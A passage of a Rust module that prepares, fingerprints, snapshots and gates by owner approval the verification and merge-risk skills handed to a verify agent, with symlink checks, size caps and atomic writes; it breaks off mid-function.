//! The skills the verify stage is handed: the repo's verification skill and
//! the bundled merge-risk skill.
//!
//! openOrchestra keeps one verification skill per repo in a store outside
//! the repo (`<store>/<repo key>/verify/SKILL.md`, with a `meta.json`
//! beside it). A repo's own skill wins over the kept one and is used where
//! it is in the worktree. Otherwise, at launch, a copy of the kept skill or
//! the template goes into the worktree's `.harness/skills/`, with a copy of
//! the merge-risk skill, so nothing an agent edits there changes the kept
//! skill; after the stage, a working draft is kept and new gotchas are
//! added.
//!
//! A verify agent follows its verification skill with the owner's own
//! privileges, so neither a repo's own skill (repo content) nor a kept one
//! (written by an earlier verify agent) is handed over until the owner
//! approved that exact content ([`skill_to_review`], [`approve_skill`]);
//! the template needs none.
//!
//! Pure filesystem functions: every write goes to a temp file in the
//! target's folder, then a rename.

use serde::{Deserialize, Serialize};
use std::fs;
use std::io;
use std::path::{Path, PathBuf};

/// The verification skill's first draft, written when a repo has none.
pub const TEMPLATE: &str = include_str!("../assets/verify-skill-template.md");

/// Warp's merge-risk skill, with the MIT notices for Warp and Matt Pocock.
pub const MERGE_RISK: &str = include_str!("../assets/merge-risk/SKILL.md");

/// The template's section headings: a draft is kept only while it has them.
pub const SECTIONS: [&str; 4] = [
    "## Start the app",
    "## Reach a change",
    "## Capture proof",
    GOTCHAS,
];

/// The heading gotchas are added under.
const GOTCHAS: &str = "## Gotchas";

/// A draft is kept only when it is smaller than this, in bytes.
pub const MAX_SKILL_BYTES: u64 = 64 * 1024;

/// At most this many gotchas are added per run.
pub const MAX_GOTCHAS: usize = 10;

/// A gotcha longer than this, in characters, is skipped.
pub const MAX_GOTCHA_CHARS: usize = 300;

/// Where a repo's own skill may sit, in search order, with each name tried
/// in [`REPO_SKILL_NAMES`] order inside each folder.
const REPO_SKILL_DIRS: [&str; 3] = [".agents/skills", ".claude/skills", "skills"];
const REPO_SKILL_NAMES: [&str; 3] = ["verify-ui", "ui-verification", "verification"];

/// A filesystem-safe name for the repo whose main worktree is
/// `main_worktree`: its folder name, made plain, and a short hash of its
/// canonical path, so two repos with the same folder name differ. The same
/// path always gives the same key.
pub fn repo_key(main_worktree: &Path) -> String {
    let path = fs::canonicalize(main_worktree).unwrap_or_else(|_| main_worktree.to_path_buf());
    let name = path
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    let mut slug = String::new();
    for ch in name.chars() {
        if ch.is_ascii_alphanumeric() {
            slug.push(ch.to_ascii_lowercase());
        } else if !slug.is_empty() && !slug.ends_with('-') {
            slug.push('-');
        }
        if slug.len() >= 40 {
            break;
        }
    }
    let slug = slug.trim_end_matches('-');
    let slug = if slug.is_empty() { "repo" } else { slug };
    let hash = fnv1a(path.to_string_lossy().as_bytes());
    format!("{slug}-{:08x}", (hash ^ (hash >> 32)) as u32)
}

/// 64-bit FNV-1a of `bytes`: stable across builds and platforms.
fn fnv1a(bytes: &[u8]) -> u64 {
    bytes.iter().fold(0xcbf2_9ce4_8422_2325, |hash, b| {
        (hash ^ u64::from(*b)).wrapping_mul(0x0000_0100_0000_01b3)
    })
}

/// The repo's own verification skill in `worktree`, the first found of
/// `.agents/skills/<n>/SKILL.md`, `.claude/skills/<n>/SKILL.md` and
/// `skills/<n>/SKILL.md`, with `<n>` tried as `verify-ui`,
/// `ui-verification`, then `verification`.
pub fn repo_skill(worktree: &Path) -> Option<PathBuf> {
    REPO_SKILL_DIRS.iter().find_map(|dir| {
        REPO_SKILL_NAMES.iter().find_map(|name| {
            let path = worktree.join(dir).join(name).join("SKILL.md");
            path.is_file().then_some(path)
        })
    })
}

/// The verification skill openOrchestra keeps for a repo.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct KeptSkill {
    pub path: PathBuf,
    /// A verify run has reached `works` with this skill.
    pub proven: bool,
}

/// What `meta.json` beside a kept skill records.
#[derive(Debug, Default, Serialize, Deserialize)]
struct Meta {
    #[serde(default)]
    proven: bool,
}

/// `<store>/<key>/verify`: the kept skill's folder.
fn kept_dir(store: &Path, key: &str) -> io::Result<PathBuf> {
    if !is_plain_key(key) {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("‘{key}’ is not a plain repo key"),
        ));
    }
    Ok(store.join(key).join("verify"))
}

/// A key made only of `[A-Za-z0-9_.-]`, and not `.` or `..`.
fn is_plain_key(key: &str) -> bool {
    !key.is_empty()
        && key != "."
        && key != ".."
        && key
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '-'))
}

/// The skill kept for repo `key` in `store`, when there is one. A missing
/// or unreadable `meta.json` reads as not proven.
pub fn kept_skill(store: &Path, key: &str) -> Option<KeptSkill> {
    let dir = kept_dir(store, key).ok()?;
    let path = dir.join("SKILL.md");
    if !path.is_file() {
        return None;
    }
    let proven = fs::read_to_string(dir.join("meta.json"))
        .ok()
        .and_then(|text| serde_json::from_str::<Meta>(&text).ok())
        .unwrap_or_default()
        .proven;
    Some(KeptSkill { path, proven })
}

/// Where the verification skill handed to a verify attempt came from.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SkillSource {
    /// The repo's own, at this path in the worktree: used as is.
    Repo(PathBuf),
    /// The one openOrchestra keeps for the repo.
    Kept,
    /// The template: the repo had none.
    Draft,
}

/// The skills handed to a verify attempt, in its worktree.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PreparedSkills {
    pub source: SkillSource,
    /// The verification skill the agent reads: the repo's own skill where
    /// it sits in the worktree (so its sibling files and relative links
    /// work), else the copy at `<worktree>/.harness/skills/verify/SKILL.md`.
    pub verify: PathBuf,
    /// The agent is to complete the skill as it learns the app: the
    /// template, or a kept skill no run has proven yet.
    pub draft: bool,
    /// `<worktree>/.harness/skills/merge-risk/SKILL.md`.
    pub merge_risk: PathBuf,
}

/// `<worktree>/.harness/skills`.
fn skills_dir(worktree: &Path) -> PathBuf {
    worktree.join(".harness").join("skills")
}

/// `<worktree>/.harness/skills/verify/SKILL.md`: where the copy of a kept
/// skill or the template goes, for a verify agent to read, and to complete
/// when it is a draft.
pub fn worktree_skill(worktree: &Path) -> PathBuf {
    skills_dir(worktree).join("verify").join("SKILL.md")
}

/// `<worktree>/.harness/proof`: where a verify agent saves its proof.
pub fn proof_dir(worktree: &Path) -> PathBuf {
    worktree.join(".harness").join("proof")
}

/// Hand repo `key`'s skills to a verify attempt in `worktree`: the repo's
/// own skill where it is (it is committed there, with any files beside
/// it), else a copy of the kept one, else the template, at
/// `.harness/skills/verify/SKILL.md`; and a copy of the merge-risk skill
/// at `.harness/skills/merge-risk/SKILL.md`. It also clears
/// `.harness/proof/` of an earlier attempt's files. The old
/// `.harness/skills/` goes first, so nothing left there (a link an agent
/// made, say) is handed over.
///
/// Nothing is removed or written outside the worktree: a `.harness` that
/// is a link or not a folder, or a `.harness/skills`, `.harness/skills/verify`
/// or `.harness/proof` that is a link, is an error.
pub fn prepare_skills(worktree: &Path, store: &Path, key: &str) -> io::Result<PreparedSkills> {
    // The key is checked whatever the source, so a bad one fails every
    // launch.
    kept_dir(store, key)?;
    prepare_allowed_skills(worktree, Some((store, key)))
}

/// Use the bundled verification template and merge-risk skill when an
/// autonomous run encounters a verification skill that still needs approval.
pub fn prepare_bundled_skills(worktree: &Path) -> io::Result<PreparedSkills> {
    prepare_allowed_skills(worktree, None)
}

fn prepare_allowed_skills(worktree: &Path, kept: Option<(&Path, &str)>) -> io::Result<PreparedSkills> {
    let skills = skills_dir(worktree);
    let proof = proof_dir(worktree);
    no_links_in_harness(worktree, &[&skills, &skills.join("verify"), &proof])?;
    remove_dir_if_there(&skills)?;
    let (source, verify, draft) = if let Some(path) = kept.and_then(|_| repo_skill(worktree)) {
        // The repo's own skill is used where it is, with its sibling files.
        (SkillSource::Repo(path.clone()), path, false)
    } else {
        let (source, text, draft) = match kept.and_then(|(store, key)| kept_skill(store, key)) {
            Some(kept) => (
                SkillSource::Kept,
                fs::read_to_string(&kept.path)?,
                !kept.proven,
            ),
            None => (SkillSource::Draft, TEMPLATE.to_string(), true),
        };
        let copy = worktree_skill(worktree);
        write_atomic(&copy, &text)?;
        (source, copy, draft)
    };
    let merge_risk = skills.join("merge-risk").join("SKILL.md");
    write_atomic(&merge_risk, MERGE_RISK)?;
    remove_dir_if_there(&proof)?;
    let rel = proof.strip_prefix(worktree).map_err(io::Error::other)?;
    os_compat::private_fs::PrivateDir::open(worktree, rel)?;
    Ok(PreparedSkills {
        source,
        verify,
        draft,
        merge_risk,
    })
}

/// A verification skill the owner is to approve before a verify agent
/// follows it, as it is now.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SkillReview {
    /// `repo`: the repo's own, in the worktree; `kept`: the one kept from
    /// an earlier verify run.
    pub source: String,
    /// Its `SKILL.md`.
    pub path: PathBuf,
    /// SHA-256 of its content ([`skill_fingerprint`]).
    pub fingerprint: String,
}

const REVIEW_REPO: &str = "repo";
const REVIEW_KEPT: &str = "kept";

/// The approved fingerprints of repo `key`'s skills, by source:
/// `<store>/<key>/approved.json`.
#[derive(Debug, Default, Serialize, Deserialize)]
struct Approved {
    #[serde(default)]
    repo: Option<String>,
    #[serde(default)]
    kept: Option<String>,
}

impl Approved {
    fn path(store: &Path, key: &str) -> io::Result<PathBuf> {
        Ok(kept_dir(store, key)?.with_file_name("approved.json"))
    }

    fn load(store: &Path, key: &str) -> io::Result<Self> {
        Ok(fs::read_to_string(Self::path(store, key)?)
            .ok()
            .and_then(|text| serde_json::from_str(&text).ok())
            .unwrap_or_default())
    }

    fn of(&mut self, source: &str) -> Option<&mut Option<String>> {
        match source {
            REVIEW_REPO => Some(&mut self.repo),
            REVIEW_KEPT => Some(&mut self.kept),
            _ => None,
        }
    }
}

/// The skill a verify attempt in `worktree` would be handed for repo `key`
/// ([`prepare_skills`] picks it the same way), approved or not: its source
/// (`repo` or `kept`) and its `SKILL.md`. `None` when it would be the
/// template. What a review names is shown or approved only when it is
/// this skill, never a path a run's record holds alone.
pub fn verify_skill(worktree: &Path, store: &Path, key: &str) -> Option<(&'static str, PathBuf)> {
    if let Some(path) = repo_skill(worktree) {
        Some((REVIEW_REPO, path))
    } else {
        kept_skill(store, key).map(|kept| (REVIEW_KEPT, kept.path))
    }
}

/// The skill a verify attempt in `worktree` would be handed for repo `key`
/// ([`prepare_skills`] picks it the same way) when the owner has not
/// approved it as it is now; `None` when it is approved, or it would be the
/// template.
pub fn skill_to_review(worktree: &Path, store: &Path, key: &str) -> io::Result<Option<SkillReview>> {
    let Some((source, path)) = verify_skill(worktree, store, key) else {
        return Ok(None);
    };
    let fingerprint = skill_fingerprint(source, &path)?;
    let mut approved = Approved::load(store, key)?;
    if approved.of(source).and_then(|a| a.as_deref()) == Some(fingerprint.as_str()) {
        return Ok(None);
    }
    Ok(Some(SkillReview {
        source: source.to_string(),
        path,
        fingerprint,
    }))
}

/// The fingerprint the owner last approved for repo `key`'s `source`
/// skill (`repo` or `kept`), if any; `None` for any other source.
pub fn approved_fingerprint(store: &Path, key: &str, source: &str) -> io::Result<Option<String>> {
    let mut approved = Approved::load(store, key)?;
    Ok(approved.of(source).and_then(|a| a.clone()))
}

/// Approve `review`'s skill for repo `key`, when it is still as it was
/// shown: `Ok(false)`, and nothing approved, when it changed since.
pub fn approve_skill(store: &Path, key: &str, review: &SkillReview) -> io::Result<bool> {
    if skill_fingerprint(&review.source, &review.path)? != review.fingerprint {
        return Ok(false);
    }
    let mut approved = Approved::load(store, key)?;
    let Some(slot) = approved.of(&review.source) else {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("‘{}’ is not a skill source", review.source),
        ));
    };
    *slot = Some(review.fingerprint.clone());
    // The snapshot goes first, and never fails an approval: without one
    // (or with a stale one) `skill_diff` has nothing to show.
    if write_snapshot(store, key, review).is_err() {
        remove_snapshot(store, key, &review.source);
    }
    let json = serde_json::to_string_pretty(&approved).map_err(io::Error::other)?;
    write_atomic(&Approved::path(store, key)?, &format!("{json}\n"))?;
    Ok(true)
}

/// A snapshot of an approved skill is kept beside `approved.json`, whose
/// format is unchanged (an older build shares the store and rewrites it):
///
/// - `<store>/<key>/approved-<source>.md`: the approved `SKILL.md`, as it was;
/// - `<store>/<key>/approved-<source>.files.json`:
///   `{"fingerprint": "<approved fingerprint>", "files": {"<relative path>": "<sha256>"}}`,
///   one entry per file in a repo skill's folder (a link by its target and
///   what it leads to); empty for a kept skill.
///
/// A snapshot is used only when its `fingerprint` is the approved one, and,
/// for a kept skill, its text still hashes to it: a build that approved
/// without writing one leaves an older snapshot that no longer matches.
const MAX_SNAPSHOT_BYTES: u64 = 256 * 1024;

#[derive(Debug, Default, Serialize, Deserialize)]
struct SnapshotMeta {
    fingerprint: String,
    #[serde(default)]
    files: std::collections::BTreeMap<String, String>,
    /// `sha_hex` of the snapshot's `.md` text: it is that text or no snapshot.
    #[serde(default)]
    text: String,
}

fn snapshot_paths(store: &Path, key: &str, source: &str) -> io::Result<(PathBuf, PathBuf)> {
    if source != REVIEW_REPO && source != REVIEW_KEPT {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("‘{source}’ is not a skill source"),
        ));
    }
    let base = Approved::path(store, key)?;
    Ok((
        base.with_file_name(format!("approved-{source}.md")),
        base.with_file_name(format!("approved-{source}.files.json")),
    ))
}

fn remove_snapshot(store: &Path, key: &str, source: &str) {
    if let Ok((md, meta)) = snapshot_paths(store, key, source) {
        let _ = fs::remove_file(md);
        let _ = fs::remove_file(meta);
    }
}

/// The text of the regular file at `path` (through a link too, as the
/// fingerprint reads it); `None` when it is over [`MAX_SNAPSHOT_BYTES`],
/// not a regular file or not text.
fn read_small(path: &Path) -> io::Result<Option<String>> {
    let meta = fs::metadata(path)?;
    if !meta.is_file() || meta.len() > MAX_SNAPSHOT_BYTES {
        return Ok(None);
    }
    Ok(String::from_utf8(fs::read(path)?).ok())
}

/// Our own snapshot file, never read through a link.
fn read_own(path: &Path) -> Option<String> {
    let meta = fs::symlink_metadata(path).ok()?;
    if !meta.is_file() || meta.len() > MAX_SNAPSHOT_BYTES {
        return None;
    }
    String::from_utf8(fs::read(path).ok()?).ok()
}

fn sha_hex(parts: &[&[u8]]) -> String {
    use sha2::{Digest, Sha256};
    let mut hash = Sha256::new();
    for p in parts {
        hash.update((p.len() as u64).to_le_bytes());
        hash.update(p);
    }
    format!("{:x}", hash.finalize())
}

/// A relative path with `/` between its parts on every OS, so the stored
/// manifest is the same everywhere.
#[cfg(windows)]
fn slashed(rel: String) -> String {
    rel.replace('\\', "/")
}

#[cfg(not(windows))]
fn slashed(rel: String) -> String {
    rel
}

/// Each file in a repo skill's folder: relative path to a hash of its
/// link target and bytes.
fn folder_hashes(path: &Path) -> io::Result<std::collections::BTreeMap<String, String>> {
    Ok(hashes_of(&skill_folder(path)?))
}

/// Each of `files` (as [`walk`] reads them) by its `/`-separated path, with
/// the hash of its link target and bytes.
fn hashes_of(files: &[FolderFile]) -> std::collections::BTreeMap<String, String> {
    files
        .iter()
        .map(|(rel, link, bytes)| {
            let hash = sha_hex(&[link.as_deref().unwrap_or_default().as_bytes(), bytes]);
            (slashed(rel.clone()), hash)
        })
        .collect()
}

/// Keep what `review`'s skill is as approved, from one read of it
/// ([`capture_skill`]).
fn write_snapshot(store: &Path, key: &str, review: &SkillReview) -> io::Result<()> {
    remove_snapshot(store, key, &review.source);
    let captured = capture_skill(review)?;
    write_snapshot_of(store, key, review, &captured)
}

/// Keep `captured` as `review`'s approved skill: its text, its folder's
/// file hashes and its fingerprint all come from that one read, and it is
/// kept only when that fingerprint is the approved one, so a snapshot never
/// holds bytes the owner did not approve. `Ok(())` without writing when it
/// is not, when the text is over the size cap or not UTF-8.
fn write_snapshot_of(store: &Path, key: &str, review: &SkillReview, captured: &Captured) -> io::Result<()> {
    let (md, meta_path) = snapshot_paths(store, key, &review.source)?;
    if captured.fingerprint != review.fingerprint || captured.text.len() as u64 > MAX_SNAPSHOT_BYTES {
        return Ok(());
    }
    let Ok(text) = std::str::from_utf8(&captured.text) else {
        return Ok(());
    };
    let files = captured.folder.as_deref().map(hashes_of).unwrap_or_default();
    let meta = SnapshotMeta {
        fingerprint: review.fingerprint.clone(),
        files,
        text: sha_hex(&[text.as_bytes()]),
    };
    let json = serde_json::to_string_pretty(&meta).map_err(io::Error::other)?;
    write_atomic(&md, text)?;
    write_atomic(&meta_path, &format!("{json}\n"))
}

/// The approved `SKILL.md` text of `source` for repo `key`, only when the
/// snapshot matches the approved fingerprint.
pub fn approved_snapshot(store: &Path, key: &str, source: &str) -> io::Result<Option<String>> {
    Ok(load_snapshot(store, key, source)?.map(|(text, _)| text))
}

fn load_snapshot(store: &Path, key: &str, source: &str) -> io::Result<Option<(String, SnapshotMeta)>> {
    let (md, meta_path) = snapshot_paths(store, key, source)?;
    let mut approved = Approved::load(store, key)?;
    let Some(approved) = approved.of(source).and_then(|a| a.clone()) else {
        return Ok(None);
    };
    let Some(meta) = read_own(&meta_path).and_then(|t| serde_json::from_str::<SnapshotMeta>(&t).ok()) else {
        return Ok(None);
    };
    let Some(text) = read_own(&md) else {
        return Ok(None);
    };
    if meta.fingerprint != approved || meta.text != sha_hex(&[text.as_bytes()]) {
        return Ok(None);
    }
    // A kept skill's fingerprint is its text's: check it is still that.
    if source == REVIEW_KEPT && kept_fingerprint(text.as_bytes()) != approved {
        return Ok(None);
    }
    Ok(Some((text, meta)))
}

/// What changed in a skill since the owner approved it.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SkillDiff {
    /// Lines of `SKILL.md` that are new.
    pub added: Vec<String>,
    /// Lines of the approved `SKILL.md` that are gone.
    pub removed: Vec<String>,
    /// Files beside `SKILL.md` (relative paths, sorted) that were added,
    /// removed or changed; always empty for a kept skill.
    pub changed_files: Vec<String>,
}

/// What changed in `review`'s skill since it was last approved; `None`
/// without a snapshot that matches the approved fingerprint, when a file
/// is too big (256 KB for `SKILL.md`) or the change too big to compare, or
/// when the fingerprint differs but no line or file does: show it whole then.
pub fn skill_diff(store: &Path, key: &str, review: &SkillReview) -> io::Result<Option<SkillDiff>> {
    let Some(snapshot) = load_snapshot(store, key, &review.source)? else {
        return Ok(None);
    };
    let Some(new) = read_small(&review.path)? else {
        return Ok(None);
    };
    diff_from(snapshot, review, &review.fingerprint, &new, || folder_hashes(&review.path))
}

/// [`skill_diff`] of `review`'s skill, read as `new` (its `SKILL.md`),
/// `now` (its folder's hashes, for a repo skill) and `fingerprint`, against
/// the approved `snapshot`.
fn diff_from(
    (old, meta): (String, SnapshotMeta),
    review: &SkillReview,
    fingerprint: &str,
    new: &str,
    now: impl FnOnce() -> io::Result<std::collections::BTreeMap<String, String>>,
) -> io::Result<Option<SkillDiff>> {
    let Some((added, removed)) = line_diff(&old, new) else {
        return Ok(None);
    };
    let mut changed_files = Vec::new();
    if review.source == REVIEW_REPO {
        let now = now()?;
        let own = review.path.file_name().map(|n| n.to_string_lossy().into_owned());
        let names: std::collections::BTreeSet<&String> = now.keys().chain(meta.files.keys()).collect();
        for name in names {
            if Some(name) == own.as_ref() {
                continue;
            }
            if now.get(name) != meta.files.get(name) {
                changed_files.push(name.clone());
            }
        }
    }
    let diff = SkillDiff {
        added,
        removed,
        changed_files,
    };
    // A change no line or file shows (line endings, a final newline, a
    // link) is no empty diff: the whole skill is shown.
    if diff == SkillDiff::default() && fingerprint != meta.fingerprint {
        return Ok(None);
    }
    Ok(Some(diff))
}

/// A skill as its approval card shows it, read in one pass, so what is
/// shown is what [`ShownSkill::fingerprint`] covers: approving `review`
/// approves it only if that is still `review.fingerprint` and the skill on
/// disk ([`approve_skill`]).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ShownSkill {
    /// [`skill_fingerprint`] of exactly the bytes read here.
    pub fingerprint: String,
    /// `SKILL.md`'s bytes.
    pub text: Vec<u8>,
    /// For a repo's own skill, the other files in its folder (relative
    /// paths, `/` between their parts, sorted); empty for a kept skill.
    pub files: Vec<String>,
    /// What changed since the last approval, from these same bytes, as
    /// [`skill_diff`] says it.
    pub diff: Option<SkillDiff>,
}

/// A skill as one read caught it: [`skill_fingerprint`] of exactly these
/// bytes, its `SKILL.md`, and for a repo's own skill every file in its
/// folder. What is shown or kept of a skill comes from one of these, so it
/// is what its fingerprint covers.
struct Captured {
    fingerprint: String,
    text: Vec<u8>,
    folder: Option<Vec<FolderFile>>,
}

/// Read `review`'s skill once ([`Captured`]). Refuses what
/// [`skill_fingerprint`] refuses (a pipe, a file or folder too big).
fn capture_skill(review: &SkillReview) -> io::Result<Captured> {
    if review.source == REVIEW_REPO {
        let folder = skill_folder(&review.path)?;
        let own = review
            .path
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        let text = folder
            .iter()
            .find(|(rel, _, _)| *rel == own)
            .map(|(_, _, bytes)| bytes.clone())
            .ok_or_else(|| io::Error::other(format!("{} is not there", review.path.display())))?;
        Ok(Captured {
            fingerprint: folder_fingerprint(&folder),
            text,
            folder: Some(folder),
        })
    } else if review.source == REVIEW_KEPT {
        let mut budget = MAX_FINGERPRINT_BYTES;
        let text = read_capped(&review.path, &mut budget)?;
        Ok(Captured {
            fingerprint: kept_fingerprint(&text),
            text,
            folder: None,
        })
    } else {
        Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("‘{}’ is not a skill source", review.source),
        ))
    }
}

/// `review`'s skill for repo `key` in `store`, read once for its approval
/// card ([`ShownSkill`]). Refuses what [`skill_fingerprint`] refuses (a
/// pipe, a file or folder too big).
pub fn shown_skill(store: &Path, key: &str, review: &SkillReview) -> io::Result<ShownSkill> {
    let Captured { fingerprint, text, folder } = capture_skill(review)?;
    let hashes = folder.as_deref().map(hashes_of).unwrap_or_default();
    let own = review.path.file_name().map(|n| slashed(n.to_string_lossy().into_owned()));
    let files = hashes.keys().filter(|f| Some(*f) != own.as_ref()).cloned().collect();
    let new = (text.len() as u64 <= MAX_SNAPSHOT_BYTES)
        .then(|| std::str::from_utf8(&text).ok())
        .flatten();
    let diff = match (load_snapshot(store, key, &review.source)?, new) {
        (Some(snapshot), Some(new)) => diff_from(snapshot, review, &fingerprint, new, || Ok(hashes))?,
        _ => None,
    };
    Ok(ShownSkill {
        fingerprint,
        text,
        files,
        diff,
    })
}

/// `(added, removed)` lines going from `old` to `new`: an ordered (LCS)
/// diff of what lies between their common start and end; `None` past 4
/// million cells (a loose comparison could hide a moved line).
fn line_diff(old: &str, new: &str) -> Option<(Vec<String>, Vec<String>)> {
    let a: Vec<&str> = old.lines().collect();
    let b: Vec<&str> = new.lines().collect();
    let start = a.iter().zip(&b).take_while(|(x, y)| x == y).count();
    let end = a[start..]
        .iter()
        .rev()
        .zip(b[start..].iter().rev())
        .take_while(|(x, y)| x == y)
        .count();
    let (a, b) = (&a[start..a.len() - end], &b[start..b.len() - end]);
    let own = |l: &&str| l.to_string();
    if a.len().saturating_mul(b.len()) > 4_000_000 {
        return None;
    }
    let w = b.len() + 1;
    let mut t = vec![0u32; (a.len() + 1) * w];
    for i in (0..a.len()).rev() {
        for j in (0..b.len()).rev() {
            t[i * w + j] = if a[i] == b[j] {
                t[(i + 1) * w + j + 1] + 1
            } else {
                t[(i + 1) * w + j].max(t[i * w + j + 1])
            };
        }
    }
    let (mut i, mut j) = (0, 0);
    let (mut added, mut removed) = (Vec::new(), Vec::new());
    while i < a.len() && j < b.len() {
        if a[i] == b[j] {
            i += 1;
            j += 1;
        } else if t[(i + 1) * w + j] >= t[i * w + j + 1] {
            removed.push(own(&a[i]));
            i += 1;
        } else {
            added.push(own(&b[j]));
            j += 1;
        }
    }
    removed.extend(a[i..].iter().map(own));
    added.extend(b[j..].iter().map(own));
    Some((added, removed))
}

/// SHA-256 of what a verify agent following the skill at `path` reads: a
/// kept skill's `SKILL.md`; for a repo's own, every file in its folder
/// (the agent is pointed at it with its sibling files), by relative path,
/// a link by its target and what it leads to.
pub fn skill_fingerprint(source: &str, path: &Path) -> io::Result<String> {
    use sha2::{Digest, Sha256};
    let mut hash = Sha256::new();
    let mut add = |label: &str, bytes: &[u8]| {
        hash.update((label.len() as u64).to_le_bytes());
        hash.update(label.as_bytes());
        hash.update((bytes.len() as u64).to_le_bytes());
        hash.update(bytes);
    };
    if source == REVIEW_REPO {
        return Ok(folder_fingerprint(&skill_folder(path)?));
    } else {
        let mut budget = MAX_FINGERPRINT_BYTES;
        add("SKILL.md", &read_capped(path, &mut budget)?);
    }
    Ok(format!("{:x}", hash.finalize()))
}

/// A file as [`walk`] reads it: its relative path, its link target when it
/// is a link, and its bytes.
type FolderFile = (String, Option<String>, Vec<u8>);

/// Every file in the folder of the repo skill at `path`, as [`walk`] reads
/// them.
fn skill_folder(path: &Path) -> io::Result<Vec<FolderFile>> {
    let dir = path
        .parent()
        .ok_or_else(|| io::Error::other(format!("{} has no folder", path.display())))?;
    let mut files = Vec::new();
    let mut budget = MAX_FINGERPRINT_BYTES;
    walk(dir, dir, &mut files, &mut budget)?;
    Ok(files)
}

/// [`skill_fingerprint`] of a repo skill whose folder holds `files`.
fn folder_fingerprint(files: &[FolderFile]) -> String {
    use sha2::{Digest, Sha256};
    let mut hash = Sha256::new();
    let mut add = |label: &str, bytes: &[u8]| {
        hash.update((label.len() as u64).to_le_bytes());
        hash.update(label.as_bytes());
        hash.update((bytes.len() as u64).to_le_bytes());
        hash.update(bytes);
    };
    for (rel, link, bytes) in files {
        add(&format!("{}{rel}", if link.is_some() { "link:" } else { "file:" }), link.as_deref().unwrap_or_default().as_bytes());
        add(rel, bytes);
    }
    format!("{:x}", hash.finalize())
}

/// [`skill_fingerprint`] of a kept skill whose `SKILL.md` is `bytes`.
fn kept_fingerprint(bytes: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    let mut hash = Sha256::new();
    for part in [&b"SKILL.md"[..], bytes] {
        hash.update((part.len() as u64).to_le_bytes());
        hash.update(part);
    }
    format!("{:x}", hash.finalize())
}

/// At most this many bytes are read to fingerprint a skill: the skill's
/// folder comes from the repo, and it is read before the stage starts.
const MAX_FINGERPRINT_BYTES: u64 = 8 * 1024 * 1024;

/// The bytes of `path`, which must be a regular file (through a link too)
/// no bigger than what is left of `budget`; anything else (a device, a
/// pipe, a file too big) is an error, and nothing is read from it.
fn read_capped(path: &Path, budget: &mut u64) -> io::Result<Vec<u8>> {
    let meta = fs::metadata(path)?;
    if !meta.is_file() {
        return Err(io::Error::other(format!("{} is not a regular file", path.display())));
    }
    if meta.len() > *budget {
        return Err(io::Error::other(format!("{} is too big to read", path.display())));
    }
    let bytes = fs::read(path)?;
    *budget = budget.saturating_sub(bytes.len() as u64);
    Ok(bytes)
}

/// Every file under `dir` (relative to `root`), sorted: its path, its link
/// target when it is a link, and the bytes it reads as (empty for a link
/// to a folder or nowhere). At most 1000 entries, and `budget` bytes in
/// all ([`read_capped`]).
fn walk(
    root: &Path,
    dir: &Path,
    out: &mut Vec<(String, Option<String>, Vec<u8>)>,
    budget: &mut u64,
) -> io::Result<()> {
    let mut entries: Vec<_> = fs::read_dir(dir)?.collect::<Result<_, _>>()?;
    entries.sort_by_key(|e| e.file_name());
    for entry in entries {
        if out.len() >= 1000 {
            return Err(io::Error::other(format!("{} has too many files", root.display())));
        }
        let path = entry.path();
        let rel = path.strip_prefix(root).unwrap_or(&path).to_string_lossy().into_owned();
        let kind = entry.file_type()?;
        if kind.is_symlink() {
            let target = fs::read_link(&path)?.to_string_lossy().into_owned();
            // A link to a folder, or to nothing, is its target alone.
            let bytes = match fs::metadata(&path) {
                Ok(meta) if meta.is_dir() => Vec::new(),
                Err(e) if e.kind() == io::ErrorKind::NotFound => Vec::new(),
                _ => read_capped(&path, budget)?,
            };
            out.push((rel, Some(target), bytes));
        } else if kind.is_dir() {
            walk(root, &path, out, budget)?;
        } else {
            out.push((rel, None, read_capped(&path, budget)?));
        }
    }
    Ok(())
}

/// What [`save_after_verify`] changed in the store.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SkillChange {
    /// The worktree's copy became the kept skill.
    pub saved: bool,
    /// The gotchas added to the kept skill, as given.
    pub gotchas_added: Vec<String>,
}

/// Keep what a verify attempt in `worktree` learned about repo `key`, whose
/// skill came from `source`:
///
/// - the repo's own skill: nothing changes;
/// - a draft, or a kept skill, when the app `works` and no run has proven
///   the kept skill (read again now, as another run may have proven one
///   meanwhile): the worktree's copy becomes the kept skill, when it still
///   has the template's section headings, is under 64 KB and is not the
///   template untouched, and it is proven;
/// - a proven kept skill (one just saved too): `gotchas` are added under
///   its `## Gotchas` heading, skipping exact duplicates, empty lines, lines
///   with a line break and lines over 300 characters, at most 10 a run;
///   none once the kept file is 64 KB or more, so it stops growing.
///
/// A skill handed over as the kept one that is gone now (Discard skill
/// while the stage ran) stays gone: nothing is saved, and no gotchas are
/// added.
///
/// A copy that can't be kept (missing, a link, too big, a heading gone,
/// untouched) is not an error: nothing is saved. A `.harness`,
/// `.harness/skills` or `.harness/skills/verify` that is a link is: the
/// copy is never read through one.
pub fn save_after_verify(
    worktree: &Path,
    store: &Path,
    key: &str,
    source: &SkillSource,
    works: bool,
    gotchas: &[String],
) -> io::Result<SkillChange> {
    let mut change = SkillChange::default();
    if matches!(source, SkillSource::Repo(_)) {
        return Ok(change);
    }
    let dir = kept_dir(store, key)?;
    let kept = kept_skill(store, key);
    if *source == SkillSource::Kept && kept.is_none() {
        return Ok(change);
    }
    let proven = kept.as_ref().is_some_and(|k| k.proven);
    if !proven && works {
        let skills = skills_dir(worktree);
        no_links_in_harness(worktree, &[&skills, &skills.join("verify")])?;
        if let Some(text) = keepable_copy(&worktree_skill(worktree)) {
            write_atomic(&dir.join("SKILL.md"), &text)?;
            let meta =
